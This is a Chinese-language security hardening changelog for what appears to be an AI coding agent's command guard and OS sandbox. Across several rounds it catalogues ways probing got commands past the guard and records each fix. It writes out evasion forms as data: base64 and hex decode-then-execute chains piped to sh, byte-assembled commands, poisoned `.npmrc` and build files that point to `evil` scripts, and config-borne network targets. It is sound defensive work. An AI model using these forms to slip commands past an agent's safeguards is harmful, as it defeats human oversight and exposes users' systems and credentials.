| P0-87 | **实锤**：`pick_backend("auto")` 在本机返回 `bwrap-hardened`，但 `_PROVIDER_BACKENDS` 不含它 → `os_boundary` 宣称 `enforced`，`execute_isolated` 实际落到 local 裸跑（`res.enforced=False`），上层只看 `decided` 就把裸跑结果当成功返回 | `_PROVIDER_BACKENDS` 加 `bwrap-hardened`；并做终态核验 |
| P0-88 | `auto` 无强后端时 `degraded` 如实降级裸跑（旧契约），边界始终没闭合 | `auto` 与 `required` 同语义：无强后端 `refused` + `applies=True`；仅 `off` 是显式逃生口且留痕；`status()` 与 docstring 口径同步 |
| P0-89 | 后端自检异常 / 边界判定异常时 `_route_sandbox_isolation` 直接 `return None` 回落裸跑 | `probe_failed` 与判定异常一律 fail-closed 拒绝文本，`execute_isolated` 调用次数为 0 |
| P0-90 | 强后端名字（microvm/jobobject 等）没有任何 OS 级执行分支时，仍会落到 local 裸跑分支 | `_execute_backend_raw` 在 local 分支前加 fail-closed `terminal_refusal` |
| P0-91 | OS 边界 `enforced` 裁决的结果只看 `res.decided`，不核验 `res.enforced` | 终态核验：`enforced` 裁决要求后端逐层证实，否则返回「OS 级执行边界未证实」拒绝，不把裸跑输出当成功 |
| P0-92 | 后台 `! cmd` 路径在 guard 之后直接裸跑 `run_in_background`，完全不过 OS 边界 | 后台路径也过 `OsBoundary.decide()`：`enforced` 时拒绝（异步无法套同步隔离执行器与终态核验），`refused`/异常 fail-closed，仅 `off` 放行 |
| P0-93 | `runtime_posture` / `shell` docstring 仍写「按 auto 降级处理」 | 口径统一为 fail-closed |
| P0-94 | `OsBoundary.from_policy` 的 `network` 默认 `False`（允许出网），与出厂 `DEFAULT_DENY_NETWORK_BY_DEFAULT=True` 不同源 | 配置缺失时按禁网处理 |

**OS 沙箱真实强制验证**（`verify_os_boundary.py`，沙箱内实测而非读宣称）：`auto` + `bwrap-hardened` → `status=enforced`、`required_layers=15` 层；`execute_isolated` 五次执行全部 `enforced=True`。沙箱内实测：`NSpid: 67`（namespace 内，非宿主 1）、`CapEff=0`、父进程注入的 `DEEPSEEK_API_KEY` 只以 `TUAN_MASKED_*` sentinel 出现、`socket()` 直接被 seccomp/netns 拒绝（**OS 层断网，不是文本判定**）、`/etc` 写返回 `Read-only file system`、工作区可写。7 项检查全 PASS。

**闭合语义验证**（`verify_closure.py`，注入探测）：auto/required 无强后端 → 拒绝且 0 次执行；自检异常 → 拒绝；`off` → 唯一逃生口；`enforced=False` → 终态拒绝；后台 `!` → 拒绝；强后端无分支 → `terminal_refusal`。

**契约升级（如实标注）**：`tests/test_b2_os_boundary.py` 的旧断言把「auto 无强后端 → degraded，既有路径逐字不变」当契约，本轮按闭合语义更新 8 处断言并补 4 条新回归；`tests/test_sandbox_system.py` 的后端名列表补 `microvm`/`bwrap-hardened`（本机真探测到后者）。`verify_fixes.py` 的「子进程凭据回显」链路在无强后端模拟下从「脱敏后执行」变成 `fail-closed 拒绝`，是闭合的预期结果而非回归；凭据隔离已由沙箱内实测覆盖。

**如实保留的既有红项**：`tests/test_fused_sandbox.py::test_manager_routes_bwrap_hardened_through_fusion` 需 `SandboxManager._run_fused`，main 与本分支的 `manager.py` 均无此方法（既有代码-测试不同步，非本轮引入），不为造绿而伪造方法。

## 第十七轮：闭合边界后的新面（P0-95 ~ P0-105，11 类问题）

第十六轮把 OS 边界做成默认强制后，反过来打这条新接线本身，发现 **11 个问题**：前 5 个都是「闭合了 A 口，B 口还开着」的实锤，后 6 个是解码器声明-实现漂移与 classify 漏标。

| 编号 | 问题 | 修法 |
|---|---|---|
| P0-95 | **实锤**：`_route_sandbox_isolation` 末尾 `return None`（`res.decided is False`）是旧实现唯一回落条件；OS 边界裁决 `enforced`，隔离执行器返回 `decided=False` 时 `run_shell` 直接落到 bare Popen 裸跑 | 改为 fail-closed 拒绝文本，闭合后只有 `off` 逃生口能返回 None |
| P0-96 | **实锤**：边界判定只在「无 L3 裁决或 `isolate=False`」时进入；ToolExecutor 写下的任一 `isolate=True` 裁决（哪怕 `backend=unknown`/`local`）整段跳过边界，真实执行落到 local 裸跑（`BARE_MARK` 输出） | 边界判定无条件先跑；`enforced` 时若 L3 裁决的 backend 与自检真值不符或 `enforced=False`，用边界裁决覆盖 |
| P0-97 | P0-90 兜底枚举 7 个后端名，`BWRAP-HARDENED`/`bwrap_hardened`/`strongbox`/`unknown` 等变体全落 local 裸跑 | 改为「凡非 local 且走到 local 分支前 = 无 OS 级执行分支」，一律 `terminal_refusal` |
| P0-98 | `docker`/`seatbelt`/`token-acl` provider 自报 `enforced=False` 但 `rc=0`（"docker 未装"/"仅 macOS"），L3 路径无终态核验，把失败/裸跑结果当成功返回 | `_run_provider` 加终态核验；`_route_sandbox_isolation` 的 P0-91 核验也放宽到 `rc<0` 情形并保留后端说明 |
| P0-99 | L3 路径不写 `ctx._os_boundary`，终态核验与状态留痕都缺失 | 由 P0-96 的无条件判定统一解决 |
| P0-100 | `openssl enc -d -hex` 在 `HEX_DECODER_RE` 声明但不在 `DECODER_RE` → 整条 hex 形态跳进出网判定面 | `DECODER_RE` 补齐 |
| P0-101 | `perl decode_base64` / `Buffer.from` / `ruby pack('m0')` 等解码器未声明 | `DECODER_RE` 补齐 |
| P0-102 | **实锤 5 条**：解码器 + 文件输入，载荷在被引用的文件里、命令文本无 blob（`bash -c "$(cat p.b64 \| base64 -d)"`、`base64 -d p.b64`、`xxd -r -p p.hex`、`openssl enc -d -a -in p.b64` 等），YOLO/确认通道全放行 | `decoded_payloads(command, workspace)` 解析命令里显式给出的路径 token，限 64KB、限纯 base64/hex 字符集、hex 与 base64 双解，产物统一过 `PAYLOADISH_RE`；证书/图片 blob 零误杀 |
| P0-103 | `hex -d` 在 HEX 解码器声明、DECODER_RE 未声明 | 同 P0-100 |
| P0-104 | `gem owner --add` / `cargo owner --add` / `git remote set-url` 漏标 EXTERNALLY_IRREVERSIBLE | `_IRREVERSIBLE` 补远端所有权/remote URL 变更 |
| P0-105 | `test_b2_os_boundary.py` 两条旧契约（L3 裁决原样传递、终态结果文本形态）与闭合语义冲突 | 按闭合语义升级断言并补 3 条新回归，如实标注为契约升级 |

**本轮最该记的一条**：P0-95 与 P0-96 都是「上一轮刚闭合的边界，还留着旧回落条件」。闭合不是加一道新门，而是**把每条能返回 None / 落 local 的路径逐个改成 fail-closed**——`decided=False` 是最后一个。

**验证**：主审计 **435 passed**（与 `test_b2_os_boundary` 合并口径）；合并 17 文件 **549 passed**, 2 skipped, 1 既有红项；20 条权威载荷 `BOTH_ALLOW=0`；四条端到端链路与官方矩阵分档不变；OS 沙箱内 7 项实测与闭合语义 7 项注入探测全部 PASS；13 个差异文件与远端 `cmp` 全一致。

**如实标注的非问题**：`os_boundary` 配置段为 list/str、`mode=None`/`OFF`/` off ` 等坏形状均按最严处理（`config_error=True` → `required`）；`probe` 返回异常形状一律 `probe_failed`/`refused` 不假装 enforced；`off` 逃生口 route=None 后仍由 `_pre_exec_guard`/`assess` 拦下 `rm -rf /` 与 `curl` 外部目标；`git config --global` 是本地文件写，不该标 EXTERNALLY_IRREVERSIBLE；`CARGO_HOME` 探测中目录不存在故无恶意配置可读，非漏扫。既有红项 `test_fused_sandbox.py::test_manager_routes_bwrap_hardened_through_fusion` 需 `SandboxManager._run_fused`（main 与分支均无，非本轮引入），不为造绿而伪造方法。

## 第十八轮：执行体清单 / 配置清单 / 写目标的枚举面（P0-106 ~ P0-118，13 类问题）

三批探测（执行体 11 + 配置根 8 + 写目标 11 + 配置声明 8；出网 IP/域名形态 15 + 分段 14 + 解码文件边界 6；状态目录/账本/边界细节约 40），确认 **13 个独立问题**。核心仍是「可枚举面没收全」，不是新接线缺陷。

| 编号 | 问题 | 修法 |
|---|---|---|
| P0-106 | `task` 读 `Taskfile.yml`，不在 `BUILD_VERBS`，投毒执行体后 YOLO/确认通道全放行 | 动词表补 7 个，并加 `VERB_EXECUTION_FILES` 默认执行体清单 |
| P0-107 | `rake` / `Rakefile` 同上 | 同上 |
| P0-108 | `meson` / `meson.build` 同上 | 同上 |
| P0-109 | `scons` / `SConstruct` 同上 | 同上 |
| P0-110 | `hatch` / `pyproject.toml` 同上 | 同上 |
| P0-111 | `pdm` / `pyproject.toml` 同上 | 同上 |
| P0-112 | `composer` / `composer.json` scripts 同上 | 动词表 + 与 `package.json` 同形状的 JSON scripts 解析 |
| P0-113 | `.gemrc` 只在 `HOME_CONFIG_FILES`，**工作区侧投毒完全不扫**（`---\n:sources:\n- http://...`） | `CONFIG_FILES` 补 `.gemrc` |
| P0-114 | 目录型写目标漏拦：`cp -t` / `cp --target-directory` / `install -t` / `tar -xf -C` / `rsync` 末参数把目标放在选项或末参数，旧 `last-arg` 只看到源文件；且 `tar -x`/`rsync`/`unzip` 不触发 `has_write`，根本不进解析 | `WRITE_OP_RE` 补 `tar -[a-z]*x`/`rsync`/`unzip`；新增 `-t`/`--target-directory`/`-C`/`--directory` 目标解析；`rsync` 进 last-arg 动词表 |
| P0-115 | 命令明确引用了解码输入文件但文件超 64KB 时**静默放行**（垫过上限即让整条解码链失明） | `DECODE_FILE_OVERSIZE` sentinel，`assess` fail-closed 拒绝（不读大文件、不放行） |
| P0-116 | `heroku apps:destroy` / `doctl compute droplet delete` / `netlify sites:delete` 漏标 EXTERNALLY_IRREVERSIBLE（已有平台规则只认空白分隔的 push/publish/deploy/rm/cp） | `_IRREVERSIBLE` 补平台 CLI 的 `destroy|delete|remove|deploy` 形态 |
| P0-117 | `firebase hosting:channel:deploy` 因冒号形态漏标 | 同 P0-116 |
| P0-118 | `npm star` / `npm unstar` 漏标远端 registry 元数据变更 | 补进 npm 元数据规则 |

**本轮主题**：第十八轮没有再出现「闭合口没焊死」类实锤，说明第十七轮的五处回落收口是有效的；新问题全部集中在**枚举面没收全**——构建动词、默认执行体文件名、配置文件清单、写目标选项形态、平台 CLI 动词。这类问题的修法天然是补清单 + 同源分派，不是加新门。

**验证**：主审计 **435 passed**；合并 17 文件 **577 passed**, 2 skipped, 1 既有红项；20 条权威载荷 `BOTH_ALLOW=0`；四条端到端链路与官方矩阵分档不变；OS 沙箱内 7 项实测与闭合语义 7 项注入探测全部 PASS；13 个差异文件与远端 `cmp` 全一致。

**如实标注的非问题**：15 种出网 IP/域名形态（十进制/八进制/hex IP、IPv6、IPv4-mapped、punycode、域名尾点、Host header、`--resolve`、`socket.connect` 等）与 14 种分段/替换形态（brace group、for/while/case、换行、subshell、eval、xargs、进程替换等）**全部已拦**，零弱项；`mv -t` 被红线库自身拦下属既有行为；`~/ok.b64` 解码输入 PASS 是 home 下无该文件的**无效载荷**；`net_gate.classify_host` 返回三元组、探针按二元组解包报错属**探针形状不匹配**，非代码问题；`pip cache purge` / `git tag -d` / `git branch -D` 是本地操作不应标外部副作用；新动词的 `cg=ALLOW` 源于 `command_guard` 取真实纳管根而探测用临时目录（前几轮已记录的 workspace 不同源口径），非绕过。既有红项 `_run_fused` 同前。

## 第十九轮：解码入口与执行体引用链（P0-119 ~ P0-129，11 类问题）

三批探测（解码器 12 + 配置声明 15 + 写目标 9 + classify 20；出网代理 10 + 分段 11 + 执行体 5 + 配置路径 8；引用链 6 + 解码文件 5 + 状态目录 7 + classify 12），确认 **11 个独立问题**。主题从「枚举面没收全」进一步收敛到**引用链与等价还原入口**。

| 编号 | 问题 | 修法 |
|---|---|---|
| P0-119 | `openssl enc -d -base64` 不在 `DECODER_RE`，等价 base64 还原入口整体跳判定面 | `DECODER_RE` 补齐 |
| P0-120 | `__import__('base64').b64decode(...)` 动态导入形态缺声明 | 同 P0-119 |
| P0-121 | `ruby -rbase64 Base64.decode64` 缺声明 | 同 P0-119 |
| P0-122 | 十六进制字节拼接 / `unicode_escape` 还原，命令文本无域名无命令词，确认通道放行 | 显式解十六进制字节序列并纳入 `PAYLOADISH_RE` 判定面 |
| P0-123 | 解码输入文件**无扩展名**（`base64 -d p`）不在 `DECODE_FILE_TOKEN_RE`，YOLO/确认通道全放行 | 新增裸 token 候选（排除已知命令词/选项），仍要求文件存在、限 64KB、纯 base64/hex 字符集、产物过 `PAYLOADISH_RE` |
| P0-124 | `awk -v out=<受保护路径>` 把写目标放在变量赋值里，重定向解析只得到变量名 `out` | `state_write_risk` 新增 `-v`/`--assign` 变量路径解析 |
| P0-125 | Rakefile `require` / `load` 外部 `.rb` 引用不展开 | 新增 `exec_body_references` 递归引用链 |
| P0-126 | Taskfile.yml `includes:` 外部 Taskfile 引用不展开 | 同 P0-125 |
| P0-127 | meson.build `subdir('sub')` 子目录 `meson.build` 不展开 | 同 P0-125 |
| P0-128 | pyproject/hatch `include = ["evil.toml"]` 外部引用不展开 | 同 P0-125 |
| P0-129 | `cap production deploy` / `kamal deploy` / `wrangler publish` / `railway up` 漏标 EXTERNALLY_IRREVERSIBLE | `_IRREVERSIBLE` 补部署平台 CLI 动词 |

**本轮主题**：所有 11 个问题都是「等价入口」或「引用链」——同一份恶意执行体换一种还原方式/换一层引用就逃出文本判定面。修法统一为**补齐声明并让引用链与默认执行体同源展开**，不动已经闭合的 OS 边界。

**验证**：主审计 **435 passed**；合并 17 文件 **598 passed**, 2 skipped, 1 既有红项；20 条权威载荷 `BOTH_ALLOW=0`；四条端到端链路与官方矩阵分档不变；OS 沙箱内 7 项实测与闭合语义 7 项注入探测全部 PASS；13 个差异文件与远端 `cmp` 全一致。

**如实标注的非问题**：15 种配置声明写法、10 种代理/出网新形态、11 种分段/替换形态、8 种配置路径 env 形态**全部已拦**，零弱项；B 批 `rake require` 的 PASS 指向不存在的 `/tmp/evil.rb`，是无效载荷（C 批用真实外部引用已拦下）；`make include` 的 DENY 理由来自同目录恶意 `package.json`，Makefile 自身 include 链由 `makefile_recipes` 已覆盖；`now --prod` / `rake db:drop` / `npm fund` 是本地或无副作用形态，不该标外部副作用；`urllib.parse.unquote` / `codecs.decode rot13` 当前被「出网总闸拒绝外部目标 urllib.parse / codecs.decode」误拒（结果安全、理由错），属既有文件名当域名误报家族，本轮未放宽以免开出新口子。既有红项 `_run_fused` 同前。

## 第二十轮：配置键/引用链/写形态的最后一圈枚举（P0-130 ~ P0-141，12 类问题）

三批探测（配置源 18 + 写目标 12 + 解码器 9；引用链 4 + classify 31 + 出网 10 + 配置路径 7；引用链相对形态 5 + 配置声明 12 + 写目标 8 + classify 16），确认 **12 个独立问题**。主题仍是枚举面，但已细到「键名」「引用语法」「写命令的第一个参数」。

| 编号 | 问题 | 修法 |
|---|---|---|
| P0-130 | `.npmrc` 的 `cafile=` / `key=` 带外部 URL，不在 `REGISTRY_LINE_RE` 键名表 | 键名表补 `cafile|keyfile|key|cert` |
| P0-131 | `.yarnrc.yml` 的 `httpProxy`/`httpsProxy` 漏键 | 键名表补 |
| P0-132 | `.cargo/config.toml` `[registries.x] index = "..."` 漏键 | 键名表补 `index` |
| P0-133 | `.condarc` `channel_alias:` 漏键 | 键名表补 `channel[-_]?alias` |
| P0-134 | `CMakeLists.txt` 的 `include(...)`、`justfile` 的 `import "..."` 引用链不展开；且 `just` 缺默认执行体条目，连 justfile 本身都不读 | `exec_body_references` 补两种引用语法，`VERB_EXECUTION_FILES` 补 `just` 的 `justfile/.justfile` |
| P0-135 | `package.json` `workspaces` 子包的 `scripts` 不扫，`pkgs/*` 下 preinstall 逃出判定面 | 解析 workspaces glob 并合并子包 scripts（限 32 模式 / 每模式 64 文件） |
| P0-136 | `tar -C .tuan` / `cpio -D .tuan` / `patch -d .tuan` 的相对 `.tuan` 目标不被 `_in_protected` 认出 | 保护目录匹配接受裸 `.tuan`；`-D`/`-d` 并入目录型目标解析 |
| P0-137 | `ed`/`perl -i`/`cpio`/`patch` 不触发 `has_write`，且 `ed <path> <<< ...` 目标是首参不是末参 | `WRITE_OP_RE` 补写触发、last-arg 动词表与 `ed` 首参解析 |
| P0-138 | `binascii.a2b_base64` 等价解码入口缺声明 | `DECODER_RE` 补齐 |
| P0-139 | YAML 源段列表项（`unsafeHttpWhitelist:` 下 `- "host"`）既非 URL 也非 key=value，完全不进判定面 | 新增 `CONFIG_YAML_HOST_RE` 段感知主机提取 |
| P0-140 | `surge --domain`/`expo publish`/`eas submit`/`fastlane deliver`/`lftp`/`rclone`/`s3cmd`/`doctl apps create-deployment` 漏标 EXTERNALLY_IRREVERSIBLE | `_IRREVERSIBLE` 补同步/发布 CLI 组 |
| P0-141 | `now --prod` 是 vercel 前身的同款部署形态，第十九轮还把它列为「不该标」 | 补标，并升级 `test_v19_local_or_inert_not_tagged` 契约（如实标注为口径升级） |

**本轮主题**：没有再出现回落路径或接线缺陷；12 个问题全是「同一份恶意执行体换一个键名 / 换一种引用语法 / 换一个写命令形态」。OS 边界与分段/出网真源保持不动。

**验证**：主审计 **435 passed**；合并 17 文件 **628 passed**, 2 skipped, 1 既有红项；20 条权威载荷 `BOTH_ALLOW=0`；四条端到端链路与官方矩阵分档不变；OS 沙箱内 7 项实测与闭合语义 7 项注入探测全部 PASS；13 个差异文件与远端 `cmp` 全一致。

**如实标注的非问题**：10 种代理/出网新形态、31 条既有 classify 形态、7 种配置路径 env 引号形态**全部已拦**；B 批 `NPM_CONFIG_USERCONFIG 引号` 的 PASS 源于探测脚本字符串拼接优先级生成了无效载荷，单独诊断确认单引号/双引号/无引号三种写法均正常拦下；`git apply --directory=.tuan` 曾被「文件名当域名」误拒，本轮目录型目标解析后改以正确理由拦下；`rake db:drop`/`npm fund` 是本地形态不该标。既有红项 `_run_fused` 同前。

**环境说明**：本轮沙盒的 Python 用户站点被重置，pytest/rich/openai 等测试依赖重新安装后全套验证重跑，结论不受影响。

## 第二十一轮：配置执行体 / 引用链深度 / 网络工具配置读取（P0-142 ~ P0-157，16 类问题）

三批探测（新配置文件 13 + 引用链 7 + 出网配置读取 6；写目标 11 + 解码器 7 + classify 16；良性基线 16），确认 **16 个独立问题**。本轮出现一个**根因级实锤**：引用链被自身去重集合截成一层。

| 编号 | 问题 | 修法 |
|---|---|---|
| P0-142 | `pipenv` 不在 BUILD_VERBS、`Pipfile` 不在配置清单，`[[source]] url=` 完全不读 | 动词表、默认执行体、配置/URL 清单、`_is_source_line` 同源补齐 |
| P0-143 | `.npmrc script-shell=./evil.sh` 把安装期脚本交给任意可执行文件，只扫键名等于放行整条执行链 | `config_exec_body_risk`：读声明的执行体文件内容再过红线库 |
| P0-144 | `.yarnrc.yml yarnPath: ./evil.js` 同上 | 同 P0-143 |
| P0-145 | `tox.ini` 不在 CONFIG_FILES / `tox` 无默认执行体条目 | 与 P0-142 同源补齐，含 `deps = -i` 源声明行 |
| P0-146 | `.condarc custom_channels:` 嵌套 channel 声明漏键 | 键名表与 `_is_source_line` 补段感知 |
| P0-147 | `CMakeLists.txt` 的 `add_subdirectory(sub)` 引用链不展开 | `exec_body_references` 补语法 |
| P0-148 | `justfile` 的 `mod sub` 模块语法不展开 | 同上（三种候选路径） |
| P0-149 | `Rakefile` 的 `import "..."` 不展开 | 同上 |
| **P0-150** | **引用链递归前先 `seen.add(q)`，子调用开头 `if rp in seen: return []` 直接返回 —— 所有引用链只有一层，多层引用整体失明**（上轮刚加的补丁自身 bug） | 去掉预填，让子调用自己管理去重 |
| P0-151 | `Makefile` 的 `include $(INC)` 变量不展开（recipe 行有展开、include 行没有） | include 行复用 `VAR_REF_RE` 展开后再拆 token |
| P0-152 | `curl -K` / `curl --config` 从配置文件读 `url = "http://..."`，命令文本无目标 | 新增 `network_config_payloads`：限 64KB 的配置内容合流进判定文本 |
| P0-153 | `wget -i` / `--input-file=` 读 URL 列表 | 同 P0-152 |
| P0-154 | `ssh -F`（ProxyCommand）/ `git -c include.path=`（proxy）读配置 | 同 P0-152，并以 `NET_CONFIG_INCLUDE_RE` 覆盖 include.path 形态 |
| P0-155 | `7z x ... -o.tuan` 输出目录紧贴 `-o`，且 `7z` 不触发写判定；`find ... -exec cp {} .tuan \;` 目标在子命令里 | 写触发表补 `7z`/`unar`，`-o` 紧贴解析与 `-exec` 子命令 token 纳入目标检查 |
| P0-156 | `cdk deploy`/`pulumi up`/`serverless deploy`/`make deploy`/`bundle exec rake release` 漏标 EXTERNALLY_IRREVERSIBLE | `_IRREVERSIBLE` 补 IaC / 发布链组 |
| P0-157 | `.yarnrc.yml npmScopes.x.npmRegistryServer:` 点号前缀键漏键 | 键名表补 `(?:npmScopes\.[\w.-]*)?npmRegistryServer` |

**本轮主题**：从「枚举面」推进到**配置文件本身成为执行体或目标载体**——判定层不能只看命令文本，必须读它引用的配置内容。同时 P0-150 再次印证：每轮补丁自身的去重/短路逻辑要反过来打一遍。

**验证**：主审计 **435 passed**；合并 17 文件 **653 passed**, 2 skipped, 1 既有红项；20 条权威载荷 `BOTH_ALLOW=0`；四条端到端链路与官方矩阵分档不变；OS 沙箱内 7 项实测与闭合语义 7 项注入探测全部 PASS；13 个差异文件与远端 `cmp` 全一致。

**如实标注的非问题**：`go.mod replace y => http://...` 不是合法 go.mod 语法（replace 不接受 URL），属无效载荷；`curl -o out.txt https://example.com/x` 被出网总闸拒 example.com 与 `find ... -exec cp` 命中致命操作红线，二者在修复前的旧版 `deny_judges`/`egress_risk` 逻辑完全一致，属既有行为而非本轮回归；为免把下载输出文件当配置读取，`-o` 已刻意从网络配置选项正则中移除；7 种解码器新形态、11 种分段形态、31 条既有 classify 形态全部已拦；良性基线 16 条新增误杀 0。既有红项 `_run_fused` 同前。

**环境说明**：沙盒 Python 用户站点再次被重置，pytest/rich/openai 等依赖重装后全套验证重跑，结论不受影响。

## 第二十二轮：脚本内容引用 / 字节拼接 / 配置超限（P0-158 ~ P0-169，12 类问题）

三批探测（命令行 env 源 8 + 执行体内容引用 7 + 配置声明 9；编码组合 5 + 写目标 10 + 出网 8 + classify 13；规模上限 4 + 路径绕过 4 + command_guard 2 + 配置执行体 3；良性基线 16），确认 **12 个独立问题**。主题是**执行体再深一层的内容引用**、**逐字节拼接送 shell**、以及**判定面上限静默跳过**。

| 编号 | 问题 | 修法 |
|---|---|---|
| P0-158 | `package.json` scripts 里 `node ./evil.js` 指向的脚本内容不进判定面（JSON 分支此前完全不走 `exec_body_references`） | 新增 `SCRIPT_FILE_REF_RE` 内容引用读取；json 分支补调用 |
| P0-159 | `tox.ini` `commands = python evil.py` 引用文件不展开 | 同 P0-158 |
| P0-160 | `justfile` recipe 里 `bash evil.sh` 引用文件不展开 | 同 P0-158 |
| P0-161 | `CMakeLists.txt` 的 `set(EVIL evil.cmake)` + `include(${EVIL})` 变量不展开 | 新增 `_cmake_expand` 后再解析 include/内容引用 |
| P0-162 | `requirements.txt` 的 `-r inner.txt` 把源声明藏到另一文件，`config_registry_risk` 只扫根文件 | 改为带去重/深度上限的队列扫描，识别 `-r`/`--requirement`/`-c`/`--constraint` |
| P0-163 | `printf '\x63\x75...' \| sh` 逐字节拼命令再送 shell，命令文本无命令词无域名 | `RUNTIME_CMD_ASSEMBLY_RE` 补 `\xNN` 序列（含双反斜杠形态），与既有 sink 判据合用 |
| P0-164 | `echo -e '\xNN...' \| bash` 同上 | 同 P0-163 |
| P0-165 | 70KB 单行配置文件里的源声明被静默跳过 | `CONFIG_OVERSIZE` 超限标记 → fail-closed（256KB / 8000 行 / 4096 字符行） |
| P0-166 | `.npmrc` 9000 行超出 `splitlines()[:8000]` 截断上限，尾部恶意 registry 静默放行 | 同 P0-165，超限不再跳过而是拒绝自动判定 |
| P0-167 | `command_guard` 非主路径对 `printf \xNN \| sh` 放行 | 随 P0-163 同源修复，`guard_command` 实测转为 BLOCK |
| P0-168 | `heroku maintenance:on` 漏标 EXTERNALLY_IRREVERSIBLE | `_IRREVERSIBLE` 补远端状态切换组 |
| P0-169 | `sentry releases delete x` 漏标 | 同 P0-168 |

**本轮主题**：前几轮把「引用链」补到多层，这轮补的是**引用链末端文件里再引用脚本**；同时把「为控规模加的截断」从静默跳过改成 fail-closed，与第十五轮 P0-86 的 DoS 收口同源。

**验证**：主审计 **435 passed**；合并 17 文件 **668 passed**, 2 skipped, 1 既有红项；20 条权威载荷 `BOTH_ALLOW=0`；四条端到端链路与官方矩阵分档不变；OS 沙箱内 7 项实测与闭合语义 7 项注入探测全部 PASS；13 个差异文件与远端 `cmp` 全一致。

**如实标注的非问题**：8 种命令行 env 源声明、10 种写目标新形态、8 种出网 IP/URL 形态、7 种解码器与分段形态、既有 classify 31 形态**全部已拦**；`go.mod replace y => ../y` 是合法且良性的载荷，PASS 正确；`git tag -d v1` 是本地操作不该标，`stripe ...` 是无效载荷；12 层 Makefile include 链、Taskfile 深链、`-include $(VAR)`、`Rakefile` 相对链均被既有实现拦下；良性基线 16 条新增误杀 0（`curl -o out.txt` 与 `find -exec cp` 两条是修复前就存在的既有行为）。既有红项 `_run_fused` 同前。

**分支维护**：本轮 `main` 前进到 v69（`176d4bc`）+ dependabot PR #2（`ff48e4e`），改动与 13 个补丁文件无重叠；22 个提交按原作者/日期/信息重建到新基线后强推。

## 第二十三轮：变量化写目标 / 二次编码 / workspaces 深链（P0-170 ~ P0-181，12 类问题）

三批探测（引用链 9 + 配置执行体 5 + 配置声明 11；编码 7 + 写目标 9 + 出网 8 + 分段 7 + classify 17；变量化写目标 7；良性基线 16），确认 **12 个独立问题**。主题是**写目标变量化**、**编码再包一层**、**workspaces 子包脚本再引用脚本**。

| 编号 | 问题 | 修法 |
|---|---|---|
| P0-170 | `package.json` workspaces 子包 `scripts` 再指向 `run.js`，只合并 scripts 文本不展开引用链 | 子包路径也调用 `exec_body_references` |
| P0-171 | `requirements.txt` 的 `-ihttp://...` 紧贴短选项，旧正则只认 `-i` 后空白 | `CONFIG_SOURCE_LINE_RE` 补 `-i(?=https?://)` |
| P0-172 | `codecs.decode(..., 'rot_13')` 包裹的 hex blob：DECODER_RE 有声明但实现不还原（且新产物没并入 texts） | `decoded_payloads` 补 rot13 还原并把 hex 结果直接并入 texts |
| P0-173 | `printf '\141\143...' \| sh` 八进制字节拼接送 shell | `RUNTIME_CMD_ASSEMBLY_RE` 补 `\NNN` 序列 |
| P0-174 | `echo -e '\0141...' \| bash` 同上 | 同 P0-173，补 `\0NNN` 形态 |
| P0-175 | `P=<受保护路径>; sed -i ... "$P"` 路径在另一段、写目标只是变量名 | `state_write_risk` 加「变量化写目标 + 同命令含状态目录」fail-closed 判据 |
| P0-176 | `D=<受保护路径>; cp ... "$D"` 同上 | 同 P0-175 |
| P0-177 | `D=.tuan; tar -xf ... -C "$D"` 同上 | 同 P0-175 |
| P0-178 | `git config --file "$P"` 同上 | 同 P0-175 |
| P0-179 | `perl -pi -e ... "$P"` 组合短选项未进写触发，且变量目标失明 | 写触发改 `perl\s+-[a-z]*i` + 同 P0-175 |
| P0-180 | `cp --backup-dir=.tuan` 等号紧贴形态不在目录型目标解析里 | 补 `--backup-dir` 与等号紧贴解析 |
| P0-181 | `netlify env:unset X` 漏标 EXTERNALLY_IRREVERSIBLE | `_IRREVERSIBLE` 补远端 env/config 删除组 |

**本轮主题**：所有 12 个都是「同一份恶意载荷换了层包装」——变量替身、二次编码、深一层引用链。P0-172 特别值得记：修的时候第一版只把还原产物加进 `blobs`，但 `blobs -> texts` 循环已经跑过，等于又造了一次「声明了不接线」，第二轮复核抓到并改成直接并入 `texts`。

**验证**：主审计 **435 passed**；合并 17 文件 **684 passed**, 2 skipped, 1 既有红项；20 条权威载荷 `BOTH_ALLOW=0`；四条端到端链路与官方矩阵分档不变；OS 沙箱内 7 项实测与闭合语义 7 项注入探测全部 PASS；13 个差异文件与远端 `cmp` 全一致。

**如实标注的非问题**：`meson subdir_done()` 是无害载荷；`git notes remove` / `git filter-branch` / `git reflog expire` / `helm repo remove` / `docker system prune -af` 都是本地操作，不该标 EXTERNALLY_IRREVERSIBLE；8 种出网新形态、7 种分段新形态、既有 classify 31 形态全部已拦；B 批「变量化写目标」几条 PASS 是未给变量赋值的无效载荷，有效形态在专项里已逐条拦下；良性基线 16 条新增误杀 0，另补 3 条「不含状态目录的普通变量命令不误杀」回归。既有红项 `_run_fused` 同前。

## 验证

- `tests/test_security_audit_hardening.py`：**435 passed**（主路径拦截、良性基线、
  判定面自身、账本完整性、`-C` / `include` / `.npmrc` 投毒，以及针对本补丁的
  12 条对抗性复核：registry 写法变体、home 侧配置、6 层 include、blobs symlink
  逃逸、解析 IP 端口策略、官方源豁免）。
- 既有安全相关测试：`test_internet_gate` / `test_regret_pill` /
  `test_security_setup` / `test_parser` / `test_safe_dispatch_contract`
  共 **94 passed**，补丁未破坏既有契约；合并串行运行 **147 passed**。
- 20 条权威载荷双模式复测：原 12 条 `BOTH_ALLOW` 全部转为 `BLOCKED`；
  收敛为 18 `BLOCKED` + 2 `YOLO_ONLY`（两条均为无恶意执行体的良性/前缀命令）。
  有确认通道时 12/12 良性基线零拦截。
- 四条端到端链路：降级裸 Popen 的子进程凭据回显为空、`getent` 出网被拦；
  provider 白名单污染后 `_configured_provider_hosts=[]` 且 `gate_allows=False`；
  journal 投毒 undo 返回 `ok:False` 且目标文件保持 `ORIGINAL`；
  `169.254.169.254` / `0.0.0.0` / `fe80::1` 在 Internet OFF 下拒绝，真回环 `127.0.0.1` 放行。
- 官方 `bypass_matrix.evaluate()` 对同一批载荷仍为 `allow 14 / flag 3 / block 3`，
  说明字符串层基准不受本补丁影响，补丁作用在护栏流水线与执行层。

无确认通道的 headless 姿态下，严格模式仍会拦 4 条「非良性但无害」的基线命令
（`curl https://pypi.org/simple/`、`LD_LIBRARY_PATH=... ./app`、`make`、长脚本），
这是既有 fail-closed 设计，不是本补丁引入的回归；有确认通道时全部放行。

## 边界

判定层仍不能替代 OS 级隔离：无强后端机器上，出网阻断依赖命令文本判定与
进程级 socket 钩子，子进程仍可绕过 Python 层钩子。生产部署仍建议
`os_boundary.mode=required`（bwrap/docker 强后端）。
